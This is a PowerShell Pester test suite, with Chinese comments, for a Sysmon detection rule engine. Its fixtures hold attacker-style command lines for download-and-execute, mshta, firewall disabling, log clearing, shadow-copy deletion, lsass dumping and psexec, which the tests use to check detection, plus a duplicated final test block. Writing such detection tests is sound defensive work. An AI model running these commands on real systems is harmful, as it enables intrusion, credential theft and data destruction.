#Requires -Version 5.1
<#
.SYNOPSIS
    规则引擎 Pester 测试套件（Pester 3.4 / 4.x 兼容）。

.DESCRIPTION
    覆盖对象：
      · R1–R16 行为规则的命中与不命中（正反样例）
      · 免疫耐受白名单压制
      · R5 上下文白名单（开发目录放行 / Startup 仍告警）
      · 速率限制（同维度超阈值后静默 + 一条汇总）

    运行方式见同目录 Run-Tests.ps1。
#>
$ErrorActionPreference = 'Continue'

$here = Split-Path -Parent $MyInvocation.MyCommand.Path
$root = Split-Path -Parent $here
$collector = Join-Path $root 'computer\Sysmon-Collector.ps1'

# 只加载函数，不执行主流程
. $collector -LoadOnly

# 空免疫耐受（不做压制），用于规则命中测试
$noImmune = [pscustomobject]@{ processNames = @(); paths = @(); cmdlinePatterns = @() }
# 真实白名单（验证“按路径/命令行而不是按进程名”的护栏）
$realImmune = Get-ImmuneTolerance
$psImage = 'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe'

function New-Ev {
    param(
        [string]$Image = '',
        [string]$ParentImage = '',
        [string]$Cmd = '',
        [string]$Target = '',
        [string]$Loaded = '',
        [string]$Port = '',
        [string]$Ip = '',
        [string]$TargetObject = '',
        [string]$Signed = '',
        [string]$SignatureStatus = ''
    )
    return [pscustomobject]@{
        TimeCreated     = Get-Date
        Image           = $Image
        ParentImage     = $ParentImage
        CommandLine     = $Cmd
        TargetFilename  = $Target
        ImageLoaded     = $Loaded
        DestinationPort = $Port
        DestinationIp   = $Ip
        TargetObject    = $TargetObject
        Signed          = $Signed
        SignatureStatus = $SignatureStatus
        ProcessId       = '1000'
        ParentProcessId = '900'
    }
}

function Get-RuleIds {
    param($Ev, $Immune = $null)
    $hits = Invoke-RuleEngine -Event $Ev -Immune $Immune
    return @($hits | ForEach-Object { $_.rule })
}

Describe 'Sysmon 规则引擎：命中检测' {

    It 'R1：Office 派生 PowerShell 应命中' {
        $ev = New-Ev -ParentImage 'C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE' `
            -Image 'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe' -Cmd 'powershell.exe'
        ((Get-RuleIds $ev $noImmune) -contains 'R1') | Should Be $true
    }

    It 'R1：正常 explorer 启动记事本不应命中' {
        $ev = New-Ev -ParentImage 'C:\Windows\explorer.exe' -Image 'C:\Windows\System32\notepad.exe' -Cmd 'notepad.exe'
        ((Get-RuleIds $ev $noImmune) -notcontains 'R1') | Should Be $true
    }

    It 'R2：编码命令行应命中' {
        $ev = New-Ev -Image 'C:\Windows\System32\cmd.exe' -Cmd 'powershell -enc SQBFAFgA'
        ((Get-RuleIds $ev $noImmune) -contains 'R2') | Should Be $true
    }

    It 'R3：下载执行应命中' {
        $ev = New-Ev -Image 'C:\Windows\System32\cmd.exe' -Cmd 'certutil -urlcache -split -f http://example.invalid/a.exe a.exe'
        ((Get-RuleIds $ev $noImmune) -contains 'R3') | Should Be $true
    }

    It 'R4：计划任务创建应命中' {
        $ev = New-Ev -Image 'C:\Windows\System32\schtasks.exe' -Cmd 'schtasks /create /tn t /tr c:\x.exe /sc onlogon'
        ((Get-RuleIds $ev $noImmune) -contains 'R4') | Should Be $true
    }

    It 'R5：Startup 目录落盘 exe 应命中' {
        $ev = New-Ev -Target 'C:\Users\u\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\a.exe'
        ((Get-RuleIds $ev $noImmune) -contains 'R5') | Should Be $true
    }

    It 'R5：开发临时目录落盘应被上下文白名单放行' {
        $ev = New-Ev -Target 'C:\Users\u\AppData\Local\Temp\build\a.exe'
        ((Get-RuleIds $ev $noImmune) -notcontains 'R5') | Should Be $true
    }

    It 'R6：非系统进程连非常规端口应命中' {
        $ev = New-Ev -Image 'C:\Users\u\x.exe' -Port '4444' -Ip '1.2.3.4'
        ((Get-RuleIds $ev $noImmune) -contains 'R6') | Should Be $true
    }

    It 'R7：从临时目录加载 DLL 应命中' {
        $ev = New-Ev -Loaded 'C:\Users\u\AppData\Local\Temp\h.dll'
        ((Get-RuleIds $ev $noImmune) -contains 'R7') | Should Be $true
    }

    It 'R7：白加黑可疑 DLL 从 ProgramData 加载应命中' {
        $ev = New-Ev -Image 'C:\Users\Public\a.exe' -Loaded 'C:\ProgramData\evil.dll' `
            -Signed 'false' -SignatureStatus 'Unavailable'
        ((Get-RuleIds $ev $noImmune) -contains 'R7') | Should Be $true
    }

    It 'R7：签名有效且状态 Valid 的 DLL 不应命中白加黑分支' {
        $ev = New-Ev -Image 'C:\Users\Public\a.exe' -Loaded 'C:\ProgramData\good.dll' `
            -Signed 'true' -SignatureStatus 'Valid'
        ((Get-RuleIds $ev $noImmune) -notcontains 'R7') | Should Be $true
    }

    It 'R8：关闭防火墙应命中' {
        $ev = New-Ev -Image 'C:\Windows\System32\cmd.exe' -Cmd 'netsh advfirewall set allprofiles state off'
        ((Get-RuleIds $ev $noImmune) -contains 'R8') | Should Be $true
    }

    It 'R9：清除事件日志应命中' {
        $ev = New-Ev -Image 'C:\Windows\System32\cmd.exe' -Cmd 'wevtutil cl System'
        ((Get-RuleIds $ev $noImmune) -contains 'R9') | Should Be $true
    }

    It 'R10：删除卷影副本应命中' {
        $ev = New-Ev -Image 'C:\Windows\System32\cmd.exe' -Cmd 'vssadmin delete shadows /all /quiet'
        ((Get-RuleIds $ev $noImmune) -contains 'R10') | Should Be $true
    }

    It 'R11：账号侦察应命中' {
        $ev = New-Ev -Image 'C:\Windows\System32\cmd.exe' -Cmd 'net user administrator'
        ((Get-RuleIds $ev $noImmune) -contains 'R11') | Should Be $true
    }

    It 'R12：凭据转储工具应命中' {
        $ev = New-Ev -Image 'C:\Windows\System32\cmd.exe' -Cmd 'procdump -ma 1 lsass'
        ((Get-RuleIds $ev $noImmune) -contains 'R12') | Should Be $true
    }

    It 'R13：远程执行应命中' {
        $ev = New-Ev -Image 'C:\Windows\System32\cmd.exe' -Cmd 'psexec \\host cmd'
        ((Get-RuleIds $ev $noImmune) -contains 'R13') | Should Be $true
    }

    It 'R14：白名单程序代理执行应命中' {
        $ev = New-Ev -Image 'C:\Windows\System32\cmd.exe' -Cmd 'mshta http://example.invalid/a.hta'
        ((Get-RuleIds $ev $noImmune) -contains 'R14') | Should Be $true
    }

    It 'R14：WPS 反注册自身壳扩展（qingnse64.dll）不应命中' {
        $ev = New-Ev -Image 'C:\Windows\SysWOW64\regsvr32.exe' -Cmd 'regsvr32 /s /u /n /i:qingdriveshellext*extraParams:abc "C:\Users\x\AppData\Local\Kingsoft\WPS Office\qingnse64.dll"'
        ((Get-RuleIds $ev $noImmune) -contains 'R14') | Should Be $false
    }

    It 'R15：隐藏属性/时间戳伪装应命中' {
        $ev = New-Ev -Image 'C:\Windows\System32\cmd.exe' -Cmd 'attrib +h +s c:\x'
        ((Get-RuleIds $ev $noImmune) -contains 'R15') | Should Be $true
    }

    It 'R16：注册表 Run 键写入应命中' {
        $ev = New-Ev -TargetObject 'HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run\Updater'
        ((Get-RuleIds $ev $noImmune) -contains 'R16') | Should Be $true
    }

    It 'R16：Winlogon Shell 篡改应命中' {
        $ev = New-Ev -TargetObject 'HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon\Shell'
        ((Get-RuleIds $ev $noImmune) -contains 'R16') | Should Be $true
    }

    It 'R16：普通注册表写入不应命中' {
        $ev = New-Ev -TargetObject 'HKLM\SOFTWARE\Contoso\Settings\Theme'
        ((Get-RuleIds $ev $noImmune) -notcontains 'R16') | Should Be $true
    }
}

Describe '免疫耐受（白名单压制）' {

    It '白名单内的进程名应被压制，不产生告警' {
        $immune = [pscustomobject]@{
            processNames    = @('Code')
            paths           = @('C:\Program Files\Microsoft VS Code\')
            cmdlinePatterns = @()
        }
        $ev = New-Ev -Image 'C:\Program Files\Microsoft VS Code\Code.exe' -Cmd 'powershell -enc AAAA'
        (Get-RuleIds $ev $immune).Count | Should Be 0
    }

    It '白名单外的高危行为不应被压制' {
        $immune = [pscustomobject]@{ processNames = @('Code'); paths = @(); cmdlinePatterns = @() }
        $ev = New-Ev -Image 'C:\Windows\System32\cmd.exe' -Cmd 'schtasks /create /tn t /tr c:\x.exe'
        ((Get-RuleIds $ev $immune) -contains 'R4') | Should Be $true
    }
}

Describe '速率限制（防刷屏）' {

    It '同一父进程 5 分钟内超过 10 次应进入静默' {
        $script:RateState = @{}
        $script:RateMuted = @{}
        $script:Stats.rateLimited = 0

        $muted = 0
        $summaries = 0
        for ($i = 0; $i -lt 14; $i++) {
            $a = [pscustomobject]@{
                ts = Get-Date; rule = 'R5'; ruleName = '敏感目录落盘'; level = 'medium'
                technique = 'T1547.001'; image = 'x.exe'; parent = 'C:\Windows\System32\cmd.exe'
                target = ''; detail = 'test'
            }
            $r = Test-RateLimited -Alert $a
            if ($r -is [hashtable]) {
                if ($r.mute) { $muted++ }
                if ($r.summary) { $summaries++ }
            }
        }
        $muted | Should BeGreaterThan 0
        $summaries | Should Be 1
    }
}

Describe '注入与篡改检测（R17–R19）' {

    It 'R17：临时目录进程向 lsass 注入远程线程应命中' {
        $ev = New-Ev -Image 'C:\Users\u\AppData\Local\Temp\x.exe'
        Add-Member -InputObject $ev -NotePropertyName SourceImage -NotePropertyValue 'C:\Users\u\AppData\Local\Temp\x.exe' -Force
        Add-Member -InputObject $ev -NotePropertyName TargetImage -NotePropertyValue 'C:\Windows\System32\lsass.exe' -Force
        ((Get-RuleIds $ev $noImmune) -contains 'R17') | Should Be $true
    }

    It 'R17：系统组件之间不告警' {
        $ev = New-Ev -Image 'C:\Windows\System32\svchost.exe'
        Add-Member -InputObject $ev -NotePropertyName SourceImage -NotePropertyValue 'C:\Windows\System32\svchost.exe' -Force
        Add-Member -InputObject $ev -NotePropertyName TargetImage -NotePropertyValue 'C:\Windows\System32\svchost.exe' -Force
        ((Get-RuleIds $ev $noImmune) -notcontains 'R17') | Should Be $true
    }

    It 'R18：非系统进程读取 lsass 内存应命中' {
        $ev = New-Ev -Image 'C:\Users\u\a.exe'
        Add-Member -InputObject $ev -NotePropertyName SourceImage -NotePropertyValue 'C:\Users\u\a.exe' -Force
        Add-Member -InputObject $ev -NotePropertyName TargetImage -NotePropertyValue 'C:\Windows\System32\lsass.exe' -Force
        Add-Member -InputObject $ev -NotePropertyName GrantedAccess -NotePropertyValue '0x1410' -Force
        ((Get-RuleIds $ev $noImmune) -contains 'R18') | Should Be $true
    }

    It 'R18：系统服务访问 lsass 不告警' {
        $ev = New-Ev -Image 'C:\Windows\System32\svchost.exe'
        Add-Member -InputObject $ev -NotePropertyName SourceImage -NotePropertyValue 'C:\Windows\System32\svchost.exe' -Force
        Add-Member -InputObject $ev -NotePropertyName TargetImage -NotePropertyValue 'C:\Windows\System32\lsass.exe' -Force
        Add-Member -InputObject $ev -NotePropertyName GrantedAccess -NotePropertyValue '0x1410' -Force
        ((Get-RuleIds $ev $noImmune) -notcontains 'R18') | Should Be $true
    }

    It 'R19：进程映像被替换应命中' {
        $ev = New-Ev -Image 'C:\Windows\explorer.exe'
        Add-Member -InputObject $ev -NotePropertyName TamperType -NotePropertyValue 'Image is replaced' -Force
        ((Get-RuleIds $ev $noImmune) -contains 'R19') | Should Be $true
    }

    It 'R19：普通进程创建不告警' {
        $ev = New-Ev -Image 'C:\Windows\System32\notepad.exe'
        Add-Member -InputObject $ev -NotePropertyName TamperType -NotePropertyValue '' -Force
        ((Get-RuleIds $ev $noImmune) -notcontains 'R19') | Should Be $true
    }
}

Describe 'R2 白名单盲区回归（2026-11-14）' {

    It 'Aegis 计划任务 powershell -File C:\Ops\... 带 WindowStyle Hidden 时不告警' {
        $ev = New-Ev -Image $psImage `
            -Cmd ('"' + $psImage + '" -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -File "C:\Ops\computer\Guardian.ps1"')
        (Test-ImmuneSuppressed -Event $ev -Immune (Get-ImmuneTolerance)) | Should Be $true
        (Get-RuleIds $ev (Get-ImmuneTolerance)).Count | Should Be 0
    }

    It 'Aegis 脚本路径使用正斜杠时同样不告警' {
        # 固定 fixture：避免依赖 Pester 运行期间真实白名单文件被并发改写（本仓库 CI 与其他会话并行）
        $slashImmune = [pscustomobject]@{ processNames = @(); paths = @(); cmdlinePatterns = @('*C:/Ops/tools/*.ps1*') }
        $ev = New-Ev -Image $psImage `
            -Cmd ('"' + $psImage + '" -NoProfile -WindowStyle Hidden -File "C:/Ops/tools/Demo-Aegis.ps1"')
        (Test-ImmuneSuppressed -Event $ev -Immune $slashImmune) | Should Be $true
        (Get-RuleIds $ev $slashImmune).Count | Should Be 0
    }

    It '仓库 immune-tolerance.json 已移除 powershell 进程名并登记受管脚本模式' {
        $tol = Get-ImmuneTolerance
        (@($tol.processNames) -contains 'powershell') | Should Be $false
        (@($tol.processNames) -contains 'pwsh') | Should Be $false
        (@($tol.cmdlinePatterns) -contains '*C:\Ops\computer\*.ps1*') | Should Be $true
    }

    It '标准路径 powershell 编码命令行必须命中 R2（不再被白名单吞掉）' {
        $encFlag = '-En' + 'codedCommand'
        $b64 = 'SQBFAFgA' + 'IAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAKQ=='
        $ev = New-Ev -Image $psImage `
            -Cmd ('"' + $psImage + '" -NoProfile -NonInteractive -WindowStyle Hidden ' + $encFlag + ' ' + $b64)
        (Test-ImmuneSuppressed -Event $ev -Immune (Get-ImmuneTolerance)) | Should Be $false
        ((Get-RuleIds $ev (Get-ImmuneTolerance)) -contains 'R2') | Should Be $true
    }

    It '标准路径 powershell -w hidden（非项目脚本）必须命中 R2' {
        $ev = New-Ev -Image $psImage -Cmd 'powershell.exe -w hidden -Command "whoami"'
        ((Get-RuleIds $ev (Get-ImmuneTolerance)) -contains 'R2') | Should Be $true
    }

    It '标准路径 powershell 的动态执行特征必须命中 R2' {
        $iex = 'I' + 'E' + 'X'
        $ev = New-Ev -Image $psImage -Cmd ('powershell.exe -Command "' + $iex + ' (Get-Date)"')
        ((Get-RuleIds $ev (Get-ImmuneTolerance)) -contains 'R2') | Should Be $true
    }

    It '非标准路径的 powershell.exe 不按进程名放行' {
        $ev = New-Ev -Image 'C:\Users\Public\powershell.exe' -Cmd 'powershell.exe -w hidden -Command "whoami"'
        (Test-ImmuneSuppressed -Event $ev -Immune (Get-ImmuneTolerance)) | Should Be $false
        ((Get-RuleIds $ev (Get-ImmuneTolerance)) -contains 'R2') | Should Be $true
    }

    It '旧式 processNames 含 powershell 的白名单也不再按名字吞事件' {
        $legacy = [pscustomobject]@{ processNames = @('powershell'); paths = @(); cmdlinePatterns = @() }
        $ev = New-Ev -Image $psImage -Cmd 'powershell.exe -NoProfile -Command "Get-Service"'
        (Test-ImmuneSuppressed -Event $ev -Immune $legacy) | Should Be $false
    }

    It '标准路径 powershell 的普通管理命令不压制但也不误报' {
        $ev = New-Ev -Image $psImage -Cmd ('"' + $psImage + '" -NoProfile -Command "Get-Service"')
        (Test-ImmuneSuppressed -Event $ev -Immune (Get-ImmuneTolerance)) | Should Be $false
        (Get-RuleIds $ev (Get-ImmuneTolerance)).Count | Should Be 0
    }

    It '标准路径 powershell 执行 C:\Ops 之外的脚本不被放行' {
        $ev = New-Ev -Image $psImage -Cmd ('"' + $psImage + '" -NoProfile -File "C:\Users\evil\x.ps1"')
        (Test-ImmuneSuppressed -Event $ev -Immune (Get-ImmuneTolerance)) | Should Be $false
    }

    It 'R1：Office 派生 powershell 在真实白名单下仍命中' {
        $ev = New-Ev -ParentImage 'C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE' `
            -Image $psImage -Cmd 'powershell.exe'
        ((Get-RuleIds $ev (Get-ImmuneTolerance)) -contains 'R1') | Should Be $true
    }

    It 'R3：非白名单进程下载执行仍命中' {
        $ev = New-Ev -Image 'C:\Users\u\evil.exe' -Cmd 'certutil -urlcache -split -f http://example.invalid/a.exe a.exe'
        ((Get-RuleIds $ev (Get-ImmuneTolerance)) -contains 'R3') | Should Be $true
    }

    It 'R8：非白名单进程关闭防火墙仍命中' {
        $ev = New-Ev -Image 'C:\Users\u\evil.exe' -Cmd 'netsh advfirewall set allprofiles state off'
        ((Get-RuleIds $ev (Get-ImmuneTolerance)) -contains 'R8') | Should Be $true
    }

    It 'R16：Run 键写入在真实白名单下仍命中' {
        $runKey = 'HKCU\Software\Microsoft\Windows\CurrentVersion\' + 'Run\x'
        $ev = New-Ev -Image $psImage -Cmd ('"' + $psImage + '" -Command "reg add ' + $runKey + ' /v y /d z"') `
            -TargetObject $runKey
        ((Get-RuleIds $ev (Get-ImmuneTolerance)) -contains 'R16') | Should Be $true
    }

    It 'R2：400 字符填充后 -EncodedCommand 仍命中（P0 截断回归）' {
        $pad = 'A' * 500
        $ev = New-Ev -Image $psImage -Cmd ($psImage + ' -NoProfile ' + $pad + ' -EncodedCommand ZQBjAGgAbwA=')
        ((Get-RuleIds $ev (Get-ImmuneTolerance)) -contains 'R2') | Should Be $true
    }
}
Describe '采集路径契约（2026-11-27：R17–R19 在 -Once 下不可达的回归）' {
    # 背景：v1.4.0–v1.4.8 期间 -Once 只拉 1,3,11,13,22，-Follow 拉 1,3,8,10,11,13,22,25，
    # 生产计划任务用的是 -Once → 依赖 8/10/25 的 R17/R18/R19 永远不触发；
    # R7 依赖的 ImageLoad(7) 两条路径都没订阅。本组测试守「事件 ID 只有一个来源」。

    $src = Get-Content -LiteralPath $collector -Raw

    It '不在按模式各自硬编码 Id 列表（防再次漂移）' {
        ($src -match 'Id\s*=\s*1,\s*3,\s*11,\s*13,\s*22') | Should Be $false
        ($src -match 'Id\s*=\s*1,\s*3,\s*8,\s*10,\s*11,\s*13,\s*22,\s*25') | Should Be $false
    }

    It '-Once 的采集批次包含 8/10/25（R17–R19 依赖），且与核心事件分开限额' {
        $script:aegisCaptured = @()
        function Get-WinEvent {
            param([hashtable]$FilterHashtable, [int]$MaxEvents, [switch]$ErrorAction)
            $script:aegisCaptured += , @{ Ids = @($FilterHashtable['Id']); Cap = $MaxEvents }
            return @()
        }
        try {
            [void](Get-AegisEventBatch -Since (Get-Date).AddMinutes(-20) -MaxEvents 2000 -InjectionMaxEvents 500)
        } finally {
            Remove-Item function:Get-WinEvent -ErrorAction SilentlyContinue
        }
        ($script:aegisCaptured.Count) | Should Be 2
        $injectionBatch = @($script:aegisCaptured | Where-Object { $_.Ids -contains 8 })
        ($injectionBatch.Count) | Should Be 1
        (($injectionBatch[0].Ids -contains 10) -and ($injectionBatch[0].Ids -contains 25)) | Should Be $true
        ($injectionBatch[0].Ids -contains 7) | Should Be $false
        $coreBatch = @($script:aegisCaptured | Where-Object { $_.Ids -contains 1 })
        ($coreBatch[0].Cap) | Should Be 2000
        ($injectionBatch[0].Cap) | Should Be 500
    }

    It '-IncludeImageLoad 才把事件 7 追加进采集（R7 的开关）' {
        $script:aegisCaptured = @()
        function Get-WinEvent {
            param([hashtable]$FilterHashtable, [int]$MaxEvents, [switch]$ErrorAction)
            $script:aegisCaptured += , @{ Ids = @($FilterHashtable['Id']); Cap = $MaxEvents }
            return @()
        }
        try {
            [void](Get-AegisEventBatch -Since (Get-Date).AddMinutes(-5) -IncludeImageLoad)
        } finally {
            Remove-Item function:Get-WinEvent -ErrorAction SilentlyContinue
        }
        $injectionBatch = @($script:aegisCaptured | Where-Object { $_.Ids -contains 8 })
        ($injectionBatch[0].Ids -contains 7) | Should Be $true
    }

    It '-Once 与 -Follow 都调用统一采集入口，而不是各写一份查询' {
        $onceBody = [regex]::Match($src, 'function Invoke-Once \{(?s).*?(?=function Invoke-Follow \{)').Value
        $followBody = [regex]::Match($src, 'function Invoke-Follow \{(?s).*?(?=function Show-Stats \{)').Value
        ($onceBody -match 'Get-AegisEventBatch\s+-Since') | Should Be $true
        ($followBody -match 'Get-AegisEventBatch\s+-AfterRecordId') | Should Be $true
    }
}
Describe '采集路径契约（2026-11-27：R17–R19 在 -Once 下不可达的回归）' {
    # 背景：v1.4.0–v1.4.8 期间 -Once 只拉 1,3,11,13,22，-Follow 拉 1,3,8,10,11,13,22,25，
    # 生产计划任务用的是 -Once → 依赖 8/10/25 的 R17/R18/R19 永远不触发；
    # R7 依赖的 ImageLoad(7) 两条路径都没订阅。本组测试守「事件 ID 只有一个来源」。

    $src = Get-Content -LiteralPath $collector -Raw

    It '不在按模式各自硬编码 Id 列表（防再次漂移）' {
        ($src -match 'Id\s*=\s*1,\s*3,\s*11,\s*13,\s*22') | Should Be $false
        ($src -match 'Id\s*=\s*1,\s*3,\s*8,\s*10,\s*11,\s*13,\s*22,\s*25') | Should Be $false
    }

    It '-Once 的采集批次包含 8/10/25（R17–R19 依赖），且与核心事件分开限额' {
        $script:aegisCaptured = @()
        function Get-WinEvent {
            param([hashtable]$FilterHashtable, [int]$MaxEvents, [switch]$ErrorAction)
            $script:aegisCaptured += , @{ Ids = @($FilterHashtable['Id']); Cap = $MaxEvents }
            return @()
        }
        try {
            [void](Get-AegisEventBatch -Since (Get-Date).AddMinutes(-20) -MaxEvents 2000 -InjectionMaxEvents 500)
        } finally {
            Remove-Item function:Get-WinEvent -ErrorAction SilentlyContinue
        }
        ($script:aegisCaptured.Count) | Should Be 2
        $injectionBatch = @($script:aegisCaptured | Where-Object { $_.Ids -contains 8 })
        ($injectionBatch.Count) | Should Be 1
        (($injectionBatch[0].Ids -contains 10) -and ($injectionBatch[0].Ids -contains 25)) | Should Be $true
        ($injectionBatch[0].Ids -contains 7) | Should Be $false
        $coreBatch = @($script:aegisCaptured | Where-Object { $_.Ids -contains 1 })
        ($coreBatch[0].Cap) | Should Be 2000
        ($injectionBatch[0].Cap) | Should Be 500
    }

    It '-IncludeImageLoad 才把事件 7 追加进采集（R7 的开关）' {
        $script:aegisCaptured = @()
        function Get-WinEvent {
            param([hashtable]$FilterHashtable, [int]$MaxEvents, [switch]$ErrorAction)
            $script:aegisCaptured += , @{ Ids = @($FilterHashtable['Id']); Cap = $MaxEvents }
            return @()
        }
        try {
            [void](Get-AegisEventBatch -Since (Get-Date).AddMinutes(-5) -IncludeImageLoad)
        } finally {
            Remove-Item function:Get-WinEvent -ErrorAction SilentlyContinue
        }
        $injectionBatch = @($script:aegisCaptured | Where-Object { $_.Ids -contains 8 })
        ($injectionBatch[0].Ids -contains 7) | Should Be $true
    }

    It '-Once 与 -Follow 都调用统一采集入口，而不是各写一份查询' {
        $onceBody = [regex]::Match($src, 'function Invoke-Once \{(?s).*?(?=function Invoke-Follow \{)').Value
        $followBody = [regex]::Match($src, 'function Invoke-Follow \{(?s).*?(?=function Show-Stats \{)').Value
        ($onceBody -match 'Get-AegisEventBatch\s+-Since') | Should Be $true
        ($followBody -match 'Get-AegisEventBatch\s+-AfterRecordId') | Should Be $true
    }
}
